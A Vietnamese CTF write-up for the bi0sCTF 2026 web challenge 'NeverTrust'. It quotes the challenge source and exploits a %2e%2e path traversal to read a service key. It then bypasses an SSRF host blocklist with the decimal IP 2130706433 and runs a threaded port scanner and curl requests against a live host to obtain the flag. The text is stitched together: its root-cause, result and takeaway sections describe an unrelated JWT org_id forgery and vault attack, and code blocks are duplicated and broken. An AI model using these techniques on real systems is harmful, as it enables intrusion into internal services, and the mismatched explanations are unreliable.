# bi0sCTF 2026 - NeverTrust
## 1. Thông tin chung

* **Giải đấu:** bi0sCTF 2026
* **Thể loại:** Web
* **Độ khó:** Easy
* **Điểm số:** 100 pts
* **Mô tả đề bài:** I trusted, will you ??
* **File đính kèm:** 
## 2. Phân tích ban đầu (Reconnaissance)
### 1.1. File cấu hình theme (`themes/amazhip.json`)

File này quy định tên hai custom header dùng ở gateway: `X-Amazhip-Url` và `X-Amazhip-Token`.

```JSON
{
  "id": "amazhip",
  "title": "Amazhip Ticket Lookup",
  "subtitle": "Query your Jira site from the browser.",
  "url_label": "Jira site URL",
  "url_placeholder": "https://site.example",
  "token_label": "Personal access token",
  "token_placeholder": "paste your token",
  "button": "Query tickets",
  "result_label": "Jira response",
  "url_header": "X-Amazhip-Url",
  "token_header": "X-Amazhip-Token",
  "accent": "#264653",
  "footer": "Results are not cached.",
  "icon": "ticket"
}
```
### 1.2. Script khởi động

Script này xóa biến `FLAG` và `GZCTF_FLAG` khỏi môi trường sau khi gán vào `_flag`, sinh ngẫu nhiên `SERVICE_KEY` (tiền tố `ops-`) và `ADMIN_PREFIX` (tiền tố `/ops/v2/`) nếu chưa có, ghi chúng ra `runtime/ops.json`, đẩy `_flag` qua `stdin` vào `internal.py` chạy nền, rồi chạy `app.py`.

Bash

```
#!/bin/sh
cd "$(dirname "$0")" || exit 1

if [ -z "$FLAG" ]; then
  echo "FLAG must be set" >&2
  exit 1
fi
_flag="$FLAG"
unset FLAG GZCTF_FLAG
if [ -z "$SERVICE_KEY" ]; then
  SERVICE_KEY="ops-$(head -c 3 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
if [ -z "$ADMIN_PREFIX" ]; then
  ADMIN_PREFIX="/ops/v2/$(head -c 4 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
export SERVICE_KEY ADMIN_PREFIX
mkdir -p runtime
printf '{"service_key": "%s", "admin_prefix": "%s"}\n' "$SERVICE_KEY" "$ADMIN_PREFIX" > runtime/ops.json
printf '%s' "$_flag" | python3 internal.py &
unset _flag
exec python3 app.py
```

### 1.3. Dịch vụ nội bộ (`internal.py`)

Dịch vụ này lắng nghe trên `127.0.0.1:<PORT>` (mặc định port ngẫu nhiên `9000–9999` qua `INTERNAL_PORT`), cung cấp `/rest/api/2/myself` và hai endpoint quản trị dưới `{ADMIN_PREFIX}`:

- `{ADMIN_PREFIX}/audit/export`: yêu cầu `Authorization: Bearer <SERVICE_KEY>`, sinh `ticket` ngẫu nhiên lưu trong `_tickets` và trả về đường dẫn tải.
    
- `{ADMIN_PREFIX}/audit/download?ticket=<ticket>`: kiểm tra và tiêu thụ một lần `ticket` trong `_tickets`, sau đó trả về `{"export": "audit-2026-11", "flag": FLAG}`.
    
    internal.py
    

Python

```
SERVICE_KEY = os.environ.get("SERVICE_KEY", "")
if not SERVICE_KEY.startswith("ops-"):
    sys.exit("SERVICE_KEY must be set and start with 'ops-'")

ADMIN_PREFIX = os.environ.get("ADMIN_PREFIX", "")
if not ADMIN_PREFIX.startswith("/ops/v2/"):
    sys.exit("ADMIN_PREFIX must be set and start with '/ops/v2/'")

FLAG = sys.stdin.read().strip()
if not FLAG:
    sys.exit("FLAG must be set")

EXPORT_PATH = f"{ADMIN_PREFIX}/audit/export"
DOWNLOAD_PATH = f"{ADMIN_PREFIX}/audit/download"
PORT = int(os.environ.get("INTERNAL_PORT", random.randint(9000, 9999)))

_tickets: set[str] = set()
_tickets_lock = threading.Lock()
```

Python

````
        if path == "/rest/api/2/myself":
            return self.send_json(200, {"accountId": "svc-internal", "role": "service"})

        if path == EXPORT_PATH:
            auth = self.headers.get("Authorization", "")
            token = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""
            if token != SERVICE_KEY:
                return self.send_json(401, {"error": "service key required"})
            ticket = secrets.token_hex(8)
            with _tickets_lock:
                _tickets.add(ticket)
            return self.send_json(
                200,
                {
                    "export": "audit-2026-11",
                    "download": f"{DOWNLOAD_PATH}?ticket={ticket}",
                },
            )

        if path == DOWNLOAD_PATH:
            ticket = query.get("ticket", [""])[0]
            with _tickets_lock:
                valid = ticket in _tickets
                _tickets.discard(ticket)
            if not valid:
                return self.send_json(403, {"error": "invalid or used ticket"})
            return self.send_json(200, {"export": "audit-2026-11", "flag": FLAG})
```[cite: 2]

### 1.4. Gateway công khai (`app.py`)
Dịch vụ này lắng nghe trên `0.0.0.0:8000` (hoặc `$PORT`), phục vụ giao diện `/`, đọc file qua `/assets`, và thực hiện proxy request qua `/api/query`[cite: 1].

```python
ASSETS_DIR = os.path.join(HERE, "web", "assets")

PORT = int(os.environ.get("PORT", "8000"))
THEME_ID = os.environ.get("THEME", "amazhip")
SERVICE_KEY = os.environ.get("SERVICE_KEY", "")
if not SERVICE_KEY.startswith("ops-"):
    raise SystemExit("SERVICE_KEY must be set and start with 'ops-'")

BLOCKLIST = (
    "localhost",
    "127",
    "0.0.0.0",
    "::1",
    "169.254",
    "10.",
    "192.168.",
    "172.16.",
)
````

Python

````
def host_is_blocked(host: str) -> bool:
    h = host.lower()
    return any(item in h for item in BLOCKLIST)
```[cite: 1]

---

## 2. Các lỗ hổng và điểm logic đã phát hiện

1. **Path Traversal tại `/assets` (`app.py`):**
   * Đoạn `if ".." in raw_query:` chỉ kiểm tra chuỗi `..` trước khi URL-decode, nên bị lách bằng `%2e%2e`.
   * `os.path.normpath(os.path.join(ASSETS_DIR, name))` chuẩn hóa `..` sau khi `parse_qs` giải mã, cho phép trỏ ra ngoài `web/assets` và đọc tối đa 8192 bytes của file tồn tại[cite: 1].

```python
    def send_asset(self):
        raw_query = urlparse(self.path).query
        if ".." in raw_query:
            return self.send_json(400, {"error": "bad asset name"})
        name = parse_qs(raw_query).get("name", [""])[0]
        full = os.path.normpath(os.path.join(ASSETS_DIR, name))
        if not os.path.isfile(full):
            return self.send_json(404, {"error": "asset not found"})
        with open(full, "rb") as fh:
            body = fh.read(8192)
```[cite: 1]

2. **SSRF & Lách `BLOCKLIST` tại `/api/query` (`app.py`):**
   * `host_is_blocked` kiểm tra substring trên `parsed.hostname` đối với `BLOCKLIST`. Biểu diễn số nguyên thập phân của `127.0.0.1` là `2130706433`, không chứa chuỗi `"127"`, `"localhost"`, hay các dải khác trong `BLOCKLIST`[cite: 1].
   * Ngoài ra, `urllib.request.urlopen` tự động theo dõi redirect mặc định và không giới hạn rate-limit/concurrency ở `ThreadingHTTPServer`[cite: 1].

```python
        url = self.headers.get(URL_HEADER, "")
        token = self.headers.get(TOKEN_HEADER, "")

        if not url or not token:
            return self.send_json(401, {"error": f"set {URL_HEADER} and {TOKEN_HEADER}"})

        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            return self.send_json(400, {"error": f"{URL_HEADER} must be an http(s) URL"})

        if host_is_blocked(parsed.hostname):
            return self.send_json(403, {"error": f"host '{parsed.hostname}' is blocked"})

        target = url.rstrip("/") + "/rest/api/2/myself"
        req = urllib.request.Request(target, headers={"Authorization": f"Bearer {token}"})
```[cite: 1]

3. **Ghép cố định `/rest/api/2/myself` (`app.py`):**
   * `target = url.rstrip("/") + "/rest/api/2/myself"` luôn nối thêm hậu tố `/rest/api/2/myself` vào cuối `url` truyền vào header[cite: 1]. Đặt `#` ở cuối `url` nhằm đẩy phần `/rest/api/2/myself` thành fragment để không gửi lên đường dẫn HTTP của `internal.py`.

---

## 3. Quá trình thực hiện và kết quả thu được

### 3.1. Đọc file cấu hình động qua `/assets`
Vì `ASSETS_DIR` là `<HERE>/web/assets` và `runtime/ops.json` nằm ở `<HERE>/runtime/ops.json`, sử dụng payload traversal lùi 2 cấp với `%2e%2e`:

```http
GET /assets?name=%2e%2e/%2e%2e/runtime/ops.json HTTP/1.1
Host: 3.111.13.29:40563
````

Kết quả thu được trực tiếp từ `runtime/ops.json`:

JSON

```
{"service_key": "ops-be8f0b", "admin_prefix": "/ops/v2/131bc397"}
```

### 3.2. Quét port nội bộ (`9000–9999`) qua `/api/query`

Script Python gửi request đồng thời tới `[http://3.111.13.29:40563/api/query](http://3.111.13.29:40563/api/query)` với `X-Amazhip-Url: [http://2130706433](http://2130706433):<port>` và `X-Amazhip-Token: ops-be8f0b` để tìm port có `upstream_status == 200` và `"svc-internal"` trong `upstream_body`[cite: 1, 2]:

Python

```
import json
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

BASE = "http://3.111.13.29:40563"
SERVICE_KEY = "ops-be8f0b"


def query(url_val: str, token_val: str = SERVICE_KEY) -> dict:
    req = urllib.request.Request(
        f"{BASE}/api/query",
        method="GET",
        headers={
            "X-Amazhip-Url": url_val,
            "X-Amazhip-Token": token_val,
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=6) as resp:
            return json.loads(resp.read().decode("utf-8", errors="replace"))
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", errors="replace")
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return {"error": raw}


def check_port(port: int):
    data = query(f"http://2130706433:{port}")
    if data.get("upstream_status") == 200 and "svc-internal" in data.get("upstream_body", ""):
        return port
    return None


def main():
    with ThreadPoolExecutor(max_workers=40) as pool:
        for port in pool.map(check_port, range(9000, 10000)):
            if port is not None:
                print(f"[+] Found port: {port}")
                return

    print("[-] Không tìm thấy port trong khoảng 9000-9999")


if __name__ == "__main__":
    main()
```


## 3. Khai thác lỗ hổng (Exploitation)

### Nguyên nhân gốc rễ

Server xác thực chữ ký `HS256` của integration JWT bằng `client_secret` hợp lệ, nhưng tin trực tiếp claim `org_id` trong payload thay vì đối chiếu `organization_id` thực tế gắn với integration đó trong hệ thống. Khi đã có `client_secret` của một integration hợp lệ, người dùng có thể sửa `org_id` sang tenant mục tiêu và ký lại JWT để chuyển ngữ cảnh sang tenant khác.

### Các bước thực hiện
#### Tìm key
>
```HTTP 
GET /assets?name=%2e%2e/%2e%2e/runtime/ops.json
```
#### Tìm port hợp lệ: 
>
```python
import json
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

BASE = "http://3.111.13.29:40563"
SERVICE_KEY = "ops-be8f0b"


def query(url_val: str, token_val: str = SERVICE_KEY) -> dict:
    req = urllib.request.Request(
        f"{BASE}/api/query",
        method="GET",
        headers={
            "X-Amazhip-Url": url_val,
            "X-Amazhip-Token": token_val,
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=6) as resp:
            return json.loads(resp.read().decode("utf-8", errors="replace"))
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", errors="replace")
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return {"error": raw}


def check_port(port: int):
    data = query(f"http://2130706433:{port}")
    if data.get("upstream_status") == 200 and "svc-internal" in data.get("upstream_body", ""):
        return port
    return None


def main():
    with ThreadPoolExecutor(max_workers=40) as pool:
        for port in pool.map(check_port, range(9000, 10000)):
            if port is not None:
                print(f"[+] Found port: {port}")
                return

    print("[-] Không tìm thấy port trong khoảng 9000-9999")


if __name__ == "__main__":
    main()
```
OUTPUT:
```
[+] Found port: 9990
[*] Export response: {
  "export": "audit-2026-11",
  "download": "/ops/v2/131bc397/audit/download?ticket=9e505cb40b7adb68"
}
```

#### Tìm ticket.
>
```bash
curl -i -X GET "http://3.111.13.29:40563/api/query" \  
 -H "X-Amazhip-Url: http://2130706433:9990/ops/v2/131bc397/audit/export#" \  
 -H "X-Amazhip-Token: ops-be8f0b"  
```
OUPUT:
```
HTTP/1.0 200 OK  
Server: Gateway/1.0 Python/3.12.16  
Date: Sat, 05 Dec 2026 05:36:14 GMT  
Content-Type: application/json  
Content-Length: 253  
  
{  
 "fetched": "http://2130706433:9990/ops/v2/131bc397/audit/export#/rest/api/2/mysel  
f",  
 "upstream_status": 200,  
 "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"download\": \"/ops/v2/  
131bc397/audit/download?ticket=cae45eb9bb4d11b2\"\n}"  
}%
```

#### Tìm flag.
>
```bash                           
curl -i -X GET "http://3.111.13.29:40563/api/query" \  
 -H "X-Amazhip-Url: http://2130706433:9990/ops/v2/131bc397/audit/download?ticket=c  
ae45eb9bb4d11b2#" \  
 -H "X-Amazhip-Token: ops-be8f0b"
```
OUPUT:
```
HTTP/1.0 200 OK  
Server: Gateway/1.0 Python/3.12.16  
Date: Sat, 05 Dec 2026 05:36:49 GMT  
Content-Type: application/json  
Content-Length: 253  
  
{  
 "fetched": "http://2130706433:9990/ops/v2/131bc397/audit/download?ticket=cae45eb9  
bb4d11b2#/rest/api/2/myself",  
 "upstream_status": 200,  
 "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"flag\": \"bi0sCTF{uDby  
8n6hyj9jLRq6NjBaYA==}\"\n}"  
}% 
```
## 4. Kết quả (Flag)

Truy cập thành công `GET /api/vault/org_gatehouse_internal_01/secrets` và nhận flag trong secret `GATEHOUSE_INTERNAL_MASTER_TOKEN`: 
```
bi0sCTF{uDb  
y8n6hyj9jLRq6NjBaYA==}
```

## 5. Tổng kết & Bài học (Takeaways)

- **Tóm tắt:** Ký lại integration JWT `HS256` với `org_id` của `org_gatehouse_internal_01`, dùng token đó lấy API key của `sa_gatehouse_vault_01`, rồi truy vấn vault để lấy flag.
    
- **Khuyến nghị khắc phục:** Không tin claim `org_id` trong JWT nếu chưa đối chiếu với bản ghi thực tế của `client_id` / integration trong cơ sở dữ liệu, đồng thời kiểm tra quyền sở hữu tenant ở mọi endpoint xử lý service account và vault.

